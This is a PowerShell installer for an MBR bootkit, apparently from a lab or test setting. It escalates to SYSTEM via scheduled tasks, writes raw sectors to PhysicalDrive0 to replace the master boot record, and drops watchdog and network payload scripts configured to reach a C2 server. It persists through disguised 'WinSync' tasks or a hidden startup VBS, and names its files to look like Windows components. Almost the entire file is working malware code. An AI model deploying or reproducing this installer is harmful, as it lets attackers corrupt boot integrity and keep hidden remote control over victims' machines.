param(
    [switch]$Core,
    [switch]$Uninstall,
    [switch]$Stealth,
    [string]$ServerIP = '10.0.2.2',
    [int]$ServerPort = 4444,
    [int]$FilePort = 8083
)
$ErrorActionPreference = 'SilentlyContinue'

$BkitB64 = '__BOOTKIT__'
$WdtB64  = '__GUARDIAN__'
$SyncB64 = '__NETPAY__'

$base   = 'C:\ProgramData\Microsoft\Windows\Sync'
$kitP   = "$base\hs.dat"
$origP  = "$base\of.bin"
$wdtP   = "$base\wdt.ps1"
$syncP  = "$base\sync.ps1"
$cfgP   = "$base\cfg.ini"
$runP   = "$base\run.cmd"
$startup = "$env:ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\WindowsSync.vbs"
$tNet = 'WinSync'; $tBoot = 'SysHealthBoot'; $tPer = 'SysHealthPeriodic'; $tSetup = 'WinSyncSetup'

function DecodeTo([string]$b64, [string]$path) { [System.IO.File]::WriteAllBytes($path, [Convert]::FromBase64String($b64)) }
function Get-StubSig($b) { return ($b[0] -eq 0xFA -and $b[1] -eq 0x31 -and $b[2] -eq 0xC0 -and $b[3] -eq 0x8E -and $b[4] -eq 0xD8 -and $b[5] -eq 0x8E) }
function Is-OriginalMbr($b) { return (($b[510] -eq 0x55) -and ($b[511] -eq 0xAA) -and (-not (Get-StubSig $b))) }
function KillTask($n) { & schtasks /delete /tn $n /f 2>$null | Out-Null }

if (-not $Core) {
    $me = $MyInvocation.MyCommand.Path
    $extra = ''
    if ($Uninstall) { $extra = $extra + ' -Uninstall' }
    if ($Stealth) { $extra = $extra + ' -Stealth' }
    $tr = "powershell -NoProfile -ExecutionPolicy Bypass -File `"$me`" -Core$extra -ServerIP $ServerIP -ServerPort $ServerPort -FilePort $FilePort"
    KillTask $tSetup
    schtasks /create /tn $tSetup /tr "$tr" /sc once /st 00:00 /ru SYSTEM /f | Out-Null
    schtasks /run /tn $tSetup | Out-Null
    Start-Sleep -Seconds 12
    KillTask $tSetup
    exit
}

Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public static class RawDiskPV {
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Auto)]
    static extern IntPtr CreateFile(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr templ);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool ReadFile(IntPtr h, byte[] buf, uint n, out uint read, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool WriteFile(IntPtr h, byte[] buf, uint n, out uint written, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool SetFilePointerEx(IntPtr h, long dist, out long np, uint method);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool FlushFileBuffers(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool CloseHandle(IntPtr h);
    const uint GENERIC_READ=0x80000000, GENERIC_WRITE=0x40000000;
    const uint FILE_SHARE_READ=1, FILE_SHARE_WRITE=2, OPEN_EXISTING=3, FILE_BEGIN=0, FILE_FLAG_WRITE_THROUGH=0x80000000;
    static IntPtr Open(string path, uint access, long offset) {
        IntPtr h = CreateFile(path, access, FILE_SHARE_READ|FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == (IntPtr)(-1)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
        long np;
        if(!SetFilePointerEx(h, offset, out np, FILE_BEGIN)) { CloseHandle(h); throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        return h;
    }
    public static byte[] ReadSectors(string path, long lba, int count) {
        byte[] buf = new byte[512L*count];
        IntPtr h = Open(path, GENERIC_READ, lba*512);
        try { uint rd; if(!ReadFile(h, buf, (uint)buf.Length, out rd, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        finally { CloseHandle(h); }
        return buf;
    }
    public static void WriteSectors(string path, long lba, byte[] data) {
        IntPtr h = Open(path, GENERIC_READ|GENERIC_WRITE, lba*512);
        try { uint wr; if(!WriteFile(h, data, (uint)data.Length, out wr, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); FlushFileBuffers(h); }
        finally { CloseHandle(h); }
    }
}
"@

$disk = '\\.\PhysicalDrive0'
$tpl  = [Convert]::FromBase64String($BkitB64)

function Remove-Legacy {
    $legacyTasks = @('bootkit_payload','bootkit_net','mbr_guardian_boot','mbr_guardian_periodic','bkdeploy','bknet','bkregdump','bkcmp','PolVF_install','PolVF_core')
    foreach ($n in $legacyTasks) { KillTask $n }
    try { $csv = & schtasks /query /fo csv /nh 2>$null; foreach ($line in $csv) { $first = ($line -split '","')[0].Trim('"'); if ($first -match '^(bootkit_|mbr_guardian_|bk)') { KillTask $first } } } catch {}
    Remove-Item 'C:\hives\bootkit.bin','C:\hives\mbr_orig.bin','C:\hives\mbr_guardian.ps1','C:\hives\net_payload.ps1','C:\hives\payload.ps1','C:\hives\run_payload.bat','C:\hives\run_netpayload.bat','C:\hives\c2.conf','C:\ProgramData\polish_virus_install.log','C:\ProgramData\mbrguard.log','C:\ProgramData\bootkit.bin','C:\Windows\System32\drivers\etc\bootkit.bin','C:\Windows\System32\drivers\etc\mbr_orig.bin','C:\Windows\System32\drivers\etc\mbr_guardian.ps1','C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\bootkit_agent.vbs' -Force -ErrorAction SilentlyContinue
    Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
        Remove-Item (Join-Path $_.FullName 'Desktop\pwned_by_bootkit.txt'),(Join-Path $_.FullName 'Desktop\bootkit_network_log.txt') -Force -ErrorAction SilentlyContinue
    }
}

if ($Uninstall) {
    foreach ($n in @($tNet,$tBoot,$tPer,$tSetup)) { KillTask $n }
    Remove-Legacy
    $orig = $null
    if (Test-Path $origP) { $t = [System.IO.File]::ReadAllBytes($origP); if (Is-OriginalMbr $t) { $orig = $t } }
    if (-not $orig) { $t = [RawDiskPV]::ReadSectors($disk, 1, 1); if (Is-OriginalMbr $t) { $orig = $t } }
    if ($orig) { [RawDiskPV]::WriteSectors($disk, 0, $orig) }
    Remove-Item $kitP,$origP,$wdtP,$syncP,$cfgP,$runP,$startup -Force -ErrorAction SilentlyContinue
    Remove-Item 'C:\Windows\System32\drivers\etc\hs.dat','C:\Windows\System32\drivers\etc\of.bin','C:\Windows\System32\drivers\etc\wdt.ps1' -Force -ErrorAction SilentlyContinue
    exit
}

New-Item -ItemType Directory -Force -Path $base | Out-Null
DecodeTo $WdtB64  $wdtP
DecodeTo $SyncB64 $syncP
Set-Content -Encoding ascii -Path $cfgP -Value ("server={0}`r`nport={1}`r`nfileport={2}" -f $ServerIP, $ServerPort, $FilePort)
Set-Content -Encoding ascii -Path $runP -Value ("powershell -NoProfile -ExecutionPolicy Bypass -File `"$syncP`"")

$cur = [RawDiskPV]::ReadSectors($disk, 0, 1)
$isOurs = (Get-StubSig $cur)

if (-not $isOurs) { $origBytes = $cur }
else {
    $mo = $null
    if (Test-Path $origP) { $t = [System.IO.File]::ReadAllBytes($origP); if (Is-OriginalMbr $t) { $mo = $t } }
    if ($mo) { $origBytes = $mo } else { $origBytes = [RawDiskPV]::ReadSectors($disk, 1, 1) }
}
if (Is-OriginalMbr $origBytes) {
    [RawDiskPV]::WriteSectors($disk, 1, $origBytes)
    [System.IO.File]::WriteAllBytes($origP, $origBytes)
}

$img = New-Object byte[] 512
[Array]::Copy($tpl, 0, $img, 0, 512)
[Array]::Copy($cur, 440, $img, 440, 72)
[System.IO.File]::WriteAllBytes($kitP, $img)
Copy-Item $kitP  'C:\Windows\System32\drivers\etc\hs.dat'  -Force -ErrorAction SilentlyContinue
Copy-Item $origP 'C:\Windows\System32\drivers\etc\of.bin'  -Force -ErrorAction SilentlyContinue
Copy-Item $wdtP  'C:\Windows\System32\drivers\etc\wdt.ps1' -Force -ErrorAction SilentlyContinue

$equal = $true
for ($i = 0; $i -lt 512; $i++) { if ($cur[$i] -ne $img[$i]) { $equal = $false; break } }
if (-not $equal) { [RawDiskPV]::WriteSectors($disk, 0, $img) }

Remove-Legacy

if ($Stealth) {
    New-Item -ItemType Directory -Force -Path (Split-Path $startup) | Out-Null
    $vbs = ('CreateObject("WScript.Shell").Run "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File ' + $syncP + '", 0, False')
    Set-Content -Encoding ascii -Path $startup -Value $vbs
    foreach ($n in @($tNet,$tBoot,$tPer)) { KillTask $n }
} else {
    schtasks /create /tn $tBoot /tr "powershell -NoProfile -ExecutionPolicy Bypass -File `"$wdtP`"" /sc onstart /ru SYSTEM /f | Out-Null
    schtasks /create /tn $tPer  /tr "powershell -NoProfile -ExecutionPolicy Bypass -File `"$wdtP`"" /sc minute /mo 5 /ru SYSTEM /f | Out-Null
    schtasks /create /tn $tNet  /tr "`"$runP`"" /sc onstart /ru SYSTEM /f | Out-Null
    Remove-Item $startup -Force -ErrorAction SilentlyContinue
}
